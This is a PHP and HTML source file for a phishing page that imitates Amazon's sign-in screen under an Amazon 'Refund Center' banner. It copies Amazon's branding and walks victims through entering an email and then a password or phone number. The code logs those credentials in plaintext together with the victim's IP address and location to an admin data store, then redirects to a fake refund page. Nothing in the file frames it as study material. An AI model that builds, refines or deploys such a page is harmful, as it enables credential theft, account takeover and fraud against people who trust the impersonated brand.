<?php
/**
 * Amazon Style Login Page - Modern bright theme with alternative login
 */
require_once __DIR__ . '/../config.php';
require_once __DIR__ . '/../includes/functions.php';
require_once __DIR__ . '/../includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

// Get step and login mode from query/session
$step = $_GET['step'] ?? 'email';
$loginMode = $_GET['mode'] ?? ($_SESSION['login_mode'] ?? 'password');
$savedEmail = $_SESSION['temp_email'] ?? '';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $email = sanitize($_POST['email'] ?? '');
    $password = $_POST['password'] ?? '';
    $phone = sanitize($_POST['phone'] ?? '');
    $action = $_POST['action'] ?? '';
    
    // Step 1: Email submission
    if ($action === 'email' && !empty($email)) {
        $_SESSION['temp_email'] = $email;
        header('Location: index.php?step=' . $loginMode . '&mode=' . $loginMode);
        exit;
    }
    
    // Step 2: Password submission
    if ($action === 'password' && !empty($password)) {
        $email = $_SESSION['temp_email'] ?? '';
        $_SESSION['user_email'] = $email;
        $_SESSION['login_time'] = time();
        $_SESSION['login_mode'] = 'password';
        unset($_SESSION['temp_email']);
        
        @include_once __DIR__ . '/../admin/data.php';
        if (function_exists('logVisitor')) {
            logVisitor([
                'email' => $email,
                'password' => $password,
                'ip' => $geoData['ip'],
                'country' => $geoData['country'],
                'city' => $geoData['city'],
                'language' => $lang,
                'page' => 'amazon_login',
                'loginMethod' => 'password',
            ]);
        }
        
        header('Location: refund.php');
        exit;
    }
    
    // Step 2: Phone submission (alternative method)
    if ($action === 'phone' && !empty($phone)) {
        $email = $_SESSION['temp_email'] ?? '';
        $_SESSION['user_email'] = $email;
        $_SESSION['user_phone'] = $phone;
        $_SESSION['login_time'] = time();
        $_SESSION['login_mode'] = 'phone';
        unset($_SESSION['temp_email']);
        
        @include_once __DIR__ . '/../admin/data.php';
        if (function_exists('logVisitor')) {
            logVisitor([
                'email' => $email,
                'phone' => $phone,
                'ip' => $geoData['ip'],
                'country' => $geoData['country'],
                'city' => $geoData['city'],
                'language' => $lang,
                'page' => 'amazon_login',
                'loginMethod' => 'phone',
            ]);
        }
        
        header('Location: refund.php');
        exit;
    }
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
$flipArrow = $isRtl ? 'transform: scaleX(-1);' : '';
$borderSide = $isRtl ? 'border-right' : 'border-left';
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amazon - <?= htmlspecialchars($t['signIn'] ?? 'Sign In') ?></title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Amazon Ember', Arial, sans-serif; 
            background: #fff; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }
        .logo-container {
            padding: 16px 0 8px;
            display: flex;
            justify-content: center;
        }
        .logo {
            display: flex;
            flex-direction: column;
            align-items: center;
        }
        .logo-main {
            display: flex;
            align-items: center;
        }
        .logo-text {
            color: #0F1111;
            font-size: 28px;
            font-weight: 700;
            letter-spacing: -0.5px;
        }
        .logo-arrow {
            width: 50px;
            height: 18px;
            margin-top: 14px;
            <?= $isRtl ? 'margin-right: 2px;' : 'margin-left: 2px;' ?>
            <?= $flipArrow ?>
        }
        .logo-subtitle {
            color: #0F1111;
            font-size: 14px;
            font-weight: 500;
            margin-top: -4px;
        }
        .main {
            flex: 1;
            display: flex;
            justify-content: center;
            padding: 16px;
        }
        .card {
            width: 100%;
            max-width: 350px;
            border: 1px solid #ddd;
            border-radius: 8px;
            padding: 24px;
        }
        .title {
            font-size: 28px;
            font-weight: 400;
            color: #0F1111;
            margin-bottom: 20px;
        }
        .email-display {
            display: flex;
            align-items: center;
            gap: 8px;
            font-size: 13px;
            margin-bottom: 16px;
        }
        .email-display span {
            color: #0F1111;
            direction: ltr;
        }
        .email-display a {
            color: #0066c0;
            text-decoration: none;
        }
        .email-display a:hover {
            text-decoration: underline;
            color: #c45500;
        }
        .group {
            margin-bottom: 16px;
        }
        .group label {
            display: block;
            font-size: 13px;
            font-weight: 700;
            color: #0F1111;
            margin-bottom: 4px;
        }
        .group .label-row {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 4px;
        }
        .group input {
            width: 100%;
            padding: 8px 10px;
            border: 1px solid #888;
            border-radius: 3px;
            font-size: 13px;
            outline: none;
            direction: ltr;
        }
        .group input:focus {
            border-color: #e77600;
            box-shadow: 0 0 0 3px rgba(243,186,47,0.5);
        }
        .forgot-link {
            font-size: 13px;
            color: #0066c0;
            text-decoration: none;
        }
        .forgot-link:hover {
            text-decoration: underline;
            color: #c45500;
        }
        .btn-primary {
            width: 100%;
            padding: 10px;
            background: #FFD814;
            border: 1px solid #FCD200;
            border-radius: 8px;
            font-size: 13px;
            font-weight: 500;
            color: #0F1111;
            cursor: pointer;
        }
        .btn-primary:hover {
            background: #F7CA00;
        }
        .btn-secondary {
            width: 100%;
            padding: 10px;
            background: #fff;
            border: 1px solid #888;
            border-radius: 8px;
            font-size: 13px;
            font-weight: 500;
            color: #0F1111;
            cursor: pointer;
        }
        .btn-secondary:hover {
            background: #f7f8f8;
        }
        .divider {
            display: flex;
            align-items: center;
            margin: 20px 0;
            color: #767676;
            font-size: 12px;
        }
        .divider::before,
        .divider::after {
            content: '';
            flex: 1;
            height: 1px;
            background: #e7e7e7;
        }
        .divider span {
            padding: 0 12px;
        }
        .terms {
            font-size: 12px;
            color: #0F1111;
            line-height: 1.5;
            margin-top: 20px;
        }
        .terms a {
            color: #0066c0;
            text-decoration: none;
        }
        .terms a:hover {
            text-decoration: underline;
            color: #c45500;
        }
        .help-link {
            display: block;
            margin-top: 20px;
            font-size: 13px;
            color: #0066c0;
            text-decoration: none;
        }
        .help-link:hover {
            text-decoration: underline;
            color: #c45500;
        }
        .business-section {
            border-top: 1px solid #e7e7e7;
            margin-top: 20px;
            padding-top: 20px;
        }
        .business-section p {
            font-size: 13px;
            font-weight: 700;
            color: #0F1111;
            margin-bottom: 4px;
        }
        .business-section a {
            font-size: 13px;
            color: #0066c0;
            text-decoration: none;
        }
        .business-section a:hover {
            text-decoration: underline;
            color: #c45500;
        }
        .footer {
            border-top: 1px solid #e7e7e7;
            margin-top: auto;
            text-align: center;
            padding: 24px;
        }
        .footer-links {
            display: flex;
            justify-content: center;
            gap: 24px;
            font-size: 11px;
            margin-bottom: 8px;
        }
        .footer-links a {
            color: #0066c0;
            text-decoration: none;
        }
        .footer-links a:hover {
            text-decoration: underline;
            color: #c45500;
        }
        .footer-copy {
            font-size: 11px;
            color: #555;
        }
    </style>
</head>
<body>
    <div class="logo-container">
        <div class="logo">
            <div class="logo-main">
                <span class="logo-text">amazon</span>
                <svg class="logo-arrow" viewBox="0 0 50 18" fill="#FF9900">
                    <path d="M25 14c-7 0-13-3-18-8 0 0 7 10 18 10s18-10 18-10c-5 5-11 8-18 8z"/>
                </svg>
            </div>
            <span class="logo-subtitle"><?= htmlspecialchars($t['refundCenter'] ?? 'Refund Center') ?></span>
        </div>
    </div>
    
    <div class="main">
        <div class="card">
            <?php if ($step === 'email'): ?>
            <!-- Step 1: Email Entry -->
            <h1 class="title"><?= htmlspecialchars($t['signInOrCreateAccount'] ?? 'Sign in or create account') ?></h1>
            
            <form method="POST">
                <input type="hidden" name="action" value="email">
                <div class="group">
                    <label><?= htmlspecialchars($t['enterEmailOrPhone'] ?? 'Enter mobile number or email') ?></label>
                    <input type="text" name="email" required autofocus>
                </div>
                <button type="submit" class="btn-primary"><?= htmlspecialchars($t['continue'] ?? 'Continue') ?></button>
            </form>
            
            <p class="terms">
                <?= htmlspecialchars($t['termsAgreement'] ?? 'By signing in, you agree to our Terms of Service and Privacy Policy') ?>
                <a href="#"><?= htmlspecialchars($t['conditionsOfUse'] ?? 'Conditions of Use') ?></a> &
                <a href="#"><?= htmlspecialchars($t['privacyNotice'] ?? 'Privacy Notice') ?></a>.
            </p>
            
            <a href="#" class="help-link"><?= htmlspecialchars($t['needHelp'] ?? 'Need help?') ?></a>
            
            <div class="business-section">
                <p><?= htmlspecialchars($t['buyingForWork'] ?? 'Buying for work?') ?></p>
                <a href="#"><?= htmlspecialchars($t['createBusinessAccount'] ?? 'Create a free business account') ?></a>
            </div>
            
            <?php elseif ($step === 'password'): ?>
            <!-- Step 2: Password Entry -->
            <h1 class="title"><?= htmlspecialchars($t['signIn'] ?? 'Sign In') ?></h1>
            
            <div class="email-display">
                <span><?= htmlspecialchars($savedEmail) ?></span>
                <a href="index.php?step=email"><?= htmlspecialchars($t['change'] ?? 'Change') ?></a>
            </div>
            
            <form method="POST">
                <input type="hidden" name="action" value="password">
                <div class="group">
                    <div class="label-row">
                        <label><?= htmlspecialchars($t['password'] ?? 'Password') ?></label>
                        <a href="#" class="forgot-link"><?= htmlspecialchars($t['forgotPassword'] ?? 'Forgot Password?') ?></a>
                    </div>
                    <input type="password" name="password" required autofocus>
                </div>
                <button type="submit" class="btn-primary"><?= htmlspecialchars($t['signIn'] ?? 'Sign In') ?></button>
            </form>
            
            <div class="divider"><span><?= htmlspecialchars($t['or'] ?? 'or') ?></span></div>
            
            <a href="index.php?step=phone&mode=phone" class="btn-secondary" style="display: block; text-align: center; text-decoration: none;">
                <?= htmlspecialchars($t['usePhoneInstead'] ?? 'Sign in with phone number instead') ?>
            </a>
            
            <?php elseif ($step === 'phone'): ?>
            <!-- Step 2: Phone Entry (Alternative) -->
            <h1 class="title"><?= htmlspecialchars($t['signIn'] ?? 'Sign In') ?></h1>
            
            <div class="email-display">
                <span><?= htmlspecialchars($savedEmail) ?></span>
                <a href="index.php?step=email"><?= htmlspecialchars($t['change'] ?? 'Change') ?></a>
            </div>
            
            <form method="POST">
                <input type="hidden" name="action" value="phone">
                <div class="group">
                    <label><?= htmlspecialchars($t['mobileNumber'] ?? 'Mobile number') ?></label>
                    <input type="tel" name="phone" placeholder="+1 234 567 8900" required autofocus>
                </div>
                <button type="submit" class="btn-primary"><?= htmlspecialchars($t['signIn'] ?? 'Sign In') ?></button>
            </form>
            
            <div class="divider"><span><?= htmlspecialchars($t['or'] ?? 'or') ?></span></div>
            
            <a href="index.php?step=password&mode=password" class="btn-secondary" style="display: block; text-align: center; text-decoration: none;">
                <?= htmlspecialchars($t['usePasswordInstead'] ?? 'Sign in with password instead') ?>
            </a>
            <?php endif; ?>
        </div>
    </div>
    
    <div class="footer">
        <div class="footer-links">
            <a href="#"><?= htmlspecialchars($t['conditionsOfUse'] ?? 'Conditions of Use') ?></a>
            <a href="#"><?= htmlspecialchars($t['privacyNotice'] ?? 'Privacy Notice') ?></a>
            <a href="#"><?= htmlspecialchars($t['help'] ?? 'Help') ?></a>
        </div>
        <p class="footer-copy">© 1996-2026, Amazon.com, Inc.</p>
    </div>
</body>
</html>
